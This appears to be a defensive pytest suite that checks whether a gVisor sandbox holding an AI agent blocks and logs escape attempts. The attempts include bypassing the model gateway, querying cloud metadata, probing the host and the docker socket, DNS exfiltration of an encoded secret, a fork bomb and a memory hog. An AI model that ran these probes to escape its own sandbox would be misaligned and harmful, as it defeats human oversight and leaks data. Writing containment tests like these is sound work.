"""Negative tests N1–N14 (Spike 003 v2 §C.3, hypothesis H2).

Every escape attempt must be BLOCKED and LOGGED. A blocked attempt that
leaves no trace is a failure. Run as root inside the spike VM:

    sudo /opt/evalgo-venv/bin/pytest boundary/tests -v
"""

import base64
import re
import subprocess
import time
import uuid

import pytest

from boundary import sandbox

PUBLIC_IP = "1.1.1.1"
METADATA_IP = "169.254.169.254"
ANTHROPIC_IP = "160.79.104.10"  # api.anthropic.com, used only as a literal target


def _new_id() -> str:
    return uuid.uuid4().hex[:8]


@pytest.fixture(scope="module")
def run():
    r = sandbox.create(_new_id(), index=11)
    yield r
    sandbox.teardown(r)
    assert sandbox.verify_clean(r.run_id) == []


@pytest.fixture(scope="module")
def other_run():
    r = sandbox.create(_new_id(), index=12)
    yield r
    sandbox.teardown(r)
    assert sandbox.verify_clean(r.run_id) == []


def sh(run, cmd, timeout=30):
    return sandbox.exec_in(run, cmd, timeout=timeout)


def dropped_to(run, ip: str) -> bool:
    """tcpdump prints 'IP src.port > dst.port:' (or 'dst:' for ICMP)."""
    return re.search(rf"> {re.escape(ip)}[.:]", sandbox.egress_log(run)) is not None


def dns_logged(run, name: str, rcode: str = "NXDOMAIN") -> bool:
    return any(name in line and rcode in line for line in sandbox.dns_log(run).splitlines())


# --- control: the allowed path works, so the blocks below mean something ---

def test_allowed_path_gateway_reachable(run):
    r = sh(run, "curl -s -o /dev/null -w '%{http_code}' --max-time 5 http://gateway:4000/")
    assert r.stdout == "200"
    assert dns_logged(run, "gateway.", "NOERROR")


def test_property1_no_real_credentials_in_agent(run):
    env = sh(run, "env").stdout
    keys = [line.split("=", 1)[1] for line in env.splitlines() if "KEY" in line.split("=", 1)[0]]
    assert keys and all(k == run.token for k in keys), "agent keys must be the run-scoped token"
    assert run.upstream_key not in env
    # Real directories only: gVisor's /proc and /sys are huge synthetic trees,
    # and a step that overruns its timeout kills the agent (by design).
    dirs = "/etc /tmp /home /root /usr /var /opt /srv /app"
    assert sh(run, f"grep -rqs {run.upstream_key} {dirs}", timeout=120).returncode != 0


# --- network: N1–N7 ---

def test_n1_tcp_to_ip_literal(run):
    r = sh(run, f"nc -z -w 3 {PUBLIC_IP} 443")
    assert r.returncode != 0
    assert dropped_to(run, PUBLIC_IP)


def test_n2_https_to_public_hostname(run):
    r = sh(run, "curl -s --max-time 5 https://example.com/")
    assert r.returncode != 0
    assert dns_logged(run, "example.com.")


def test_n3_model_provider_bypassing_gateway(run):
    by_name = sh(run, "curl -s --max-time 5 https://api.anthropic.com/v1/models")
    assert by_name.returncode != 0
    assert dns_logged(run, "api.anthropic.com.")
    by_ip = sh(run, f"curl -s --max-time 5 --resolve api.anthropic.com:443:{ANTHROPIC_IP} "
                    "https://api.anthropic.com/v1/models")
    assert by_ip.returncode != 0
    assert dropped_to(run, ANTHROPIC_IP)


def test_n4_cloud_metadata(run):
    r = sh(run, f"curl -s --max-time 5 http://{METADATA_IP}/latest/meta-data/")
    assert r.returncode != 0
    assert dropped_to(run, METADATA_IP)


def test_n5_host_access(run):
    by_name = sh(run, "curl -s --max-time 5 http://host.docker.internal/")
    assert by_name.returncode != 0
    assert dns_logged(run, "host.docker.internal.")
    bridge_ip = f"{run.net_prefix}.1"
    vm_ip = subprocess.run(["hostname", "-I"], capture_output=True, text=True).stdout.split()[0]
    for ip, port in ((bridge_ip, 22), (bridge_ip, 2375), (vm_ip, 22)):
        r = sh(run, f"nc -z -w 3 {ip} {port}")
        assert r.returncode != 0, f"{ip}:{port} reachable"
        assert dropped_to(run, ip), f"{ip} not logged"


def test_n6_dns_exfiltration(run):
    secret = base64.b32encode(b"customer-ssn-123").decode().strip("=").lower()
    r = sh(run, f"dig +short +time=2 +tries=1 TXT {secret}.exfil.example.net")
    assert r.stdout.strip() == ""
    assert dns_logged(run, f"{secret}.exfil.example.net.")
    direct = sh(run, f"dig +short +time=2 +tries=1 @8.8.8.8 A {secret}.exfil.example.net")
    assert not re.search(r"^\d+\.\d+\.\d+\.\d+$", direct.stdout, re.M), direct.stdout
    assert dropped_to(run, "8.8.8.8")


def test_n7_udp_and_icmp(run):
    sh(run, "echo probe | nc -u -w 1 1.0.0.1 123")
    assert dropped_to(run, "1.0.0.1")
    r = sh(run, "ping -c 1 -W 2 9.9.9.9")
    assert r.returncode != 0
    assert dropped_to(run, "9.9.9.9")


# --- host and filesystem: N8–N10 ---

def test_n8_docker_socket_and_proc(run):
    for path in ("/var/run/docker.sock", "/run/docker.sock", "/run/containerd/containerd.sock"):
        assert sh(run, f"test -e {path}").returncode != 0, f"{path} visible"
    assert "gvisor" in sh(run, "dmesg 2>/dev/null | head -1; uname -r").stdout.lower()
    info = sandbox.inspect(run)
    assert info["HostConfig"]["Runtime"] == "runsc"
    assert info["HostConfig"]["CapDrop"] == ["ALL"]
    assert info["HostConfig"]["ReadonlyRootfs"] is True
    assert info["HostConfig"]["Privileged"] is False
    mounts = [(m["Destination"], m["RW"]) for m in info["Mounts"]]
    assert mounts == [("/etc/resolv.conf", False)], mounts


def test_n9_write_outside_tmpfs(run):
    for path in ("/x", "/etc/x", "/usr/x", "/etc/resolv.conf"):
        r = sh(run, f"echo x > {path}")
        assert r.returncode != 0, f"wrote {path}"
    assert sh(run, "echo x > /tmp/ok && cat /tmp/ok").stdout.strip() == "x"


def test_n10_other_run_unreachable(run, other_run):
    assert sh(other_run, "echo canary-b > /tmp/canary && cat /tmp/canary").stdout.strip() == "canary-b"
    assert sh(run, "cat /tmp/canary").returncode != 0
    for ip, port in ((f"{other_run.net_prefix}.2", 4000), (f"{other_run.net_prefix}.53", 53),
                     (f"{other_run.net_prefix}.10", 22)):
        r = sh(run, f"nc -z -w 3 {ip} {port}")
        assert r.returncode != 0, f"reached other run at {ip}:{port}"
        assert dropped_to(run, ip)


# --- limits: N11–N13 ---

FORK_COUNT = """python3 - <<'EOF'
import os, time
n = 0
try:
    for _ in range(2000):
        if os.fork() == 0:
            time.sleep(20); os._exit(0)
        n += 1
except OSError as e:
    print("stopped", e.errno)
print("forked", n)
EOF"""


def test_n11_fork_bomb_is_contained(run):
    # Under gVisor, pids_limit caps the sandbox's *host* threads (the gVisor
    # kernel's), not guest processes. Hitting it can end the whole sandbox.
    # Both outcomes are contained; the VM must stay healthy either way.
    r = sh(run, FORK_COUNT, timeout=60)
    m = re.search(r"forked (\d+)", r.stdout)
    refused_inside = m is not None and "stopped" in r.stdout
    state = sandbox.inspect(run)["State"]
    # Docker can still say "running" for a moment after the gVisor sandbox has died
    # (15 Nov: 1 run in 6 read it too early), so give it up to 10 s to catch up.
    for _ in range(20):
        if refused_inside or not state["Running"]:
            break
        time.sleep(0.5)
        state = sandbox.inspect(run)["State"]
    sandbox_ended = not state["Running"]
    assert refused_inside or sandbox_ended, (r.returncode, r.stdout[-200:], r.stderr[-200:])
    if refused_inside:
        assert int(m.group(1)) < 128
    assert subprocess.run(["docker", "info"], capture_output=True).returncode == 0
    run.event("limit_tripped", limit="pids", refused_inside=refused_inside,
              sandbox_ended=sandbox_ended, exit_code=state["ExitCode"])
    sandbox.recreate(run)


def test_n12_memory_hog_is_killed(other_run):
    r = sh(other_run, "python3 -c 'x=[]\nwhile True: x.append(bytearray(10**7))'", timeout=60)
    assert r.returncode != 0, "memory hog was not stopped"
    info = sandbox.inspect(other_run)
    assert info["HostConfig"]["Memory"] == 256 * 1024 * 1024
    killed_sandbox = info["State"]["OOMKilled"]
    killed_process = r.returncode == 137 or "MemoryError" in r.stderr
    assert killed_sandbox or killed_process, (r.returncode, r.stderr[-300:])
    other_run.event("limit_tripped", limit="memory", oom_killed_sandbox=killed_sandbox,
                    exit_code=r.returncode)
    sandbox.recreate(other_run)


def test_n13_hang_past_step_timeout(run):
    with pytest.raises(sandbox.StepTimeout):
        sh(run, "sleep 120", timeout=3)
    assert sandbox.inspect(run)["State"]["Running"] is False
    events = (run.run_dir / "events.jsonl").read_text()
    assert '"step_timeout"' in events
    sandbox.recreate(run)


# --- teardown: N14 ---

def test_n14_teardown_leaves_nothing():
    r = sandbox.create(_new_id(), index=13)
    assert sandbox.verify_clean(r.run_id) != []  # sanity: resources exist while running
    sandbox.teardown(r)
    assert sandbox.verify_clean(r.run_id) == []
